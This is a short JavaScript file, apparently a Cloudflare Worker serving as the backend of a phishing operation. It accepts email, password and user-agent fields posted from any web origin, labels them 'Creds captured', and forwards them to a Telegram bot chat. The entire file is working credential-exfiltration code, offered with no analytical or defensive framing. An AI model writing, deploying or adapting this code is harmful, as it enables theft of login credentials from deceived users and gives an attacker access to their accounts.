export default {
  async fetch(request, env) {
    const cors = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type'
    };
    if (request.method === 'OPTIONS') return new Response(null, { headers: cors });

    let d = {};
    try { d = await request.json(); } catch (_) {}

    const msg =
      '🔴 <b>Creds captured</b>\n' +
      '📧 <code>' + (d.email || '-') + '</code>\n' +
      '🔑 <code>' + (d.password || '-') + '</code>\n' +
      '🕒 ' + new Date().toLocaleString('ro-RO') + '\n' +
      '🌐 ' + (d.ua || '-');

    await fetch('https://api.telegram.org/bot' + env.BOT_TOKEN + '/sendMessage', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: env.CHAT_ID,
        text: msg,
        parse_mode: 'HTML',
        disable_web_page_preview: true
      })
    });

    return new Response(JSON.stringify({ ok: true }), {
      headers: { ...cors, 'Content-Type': 'application/json' }
    });
  }
};
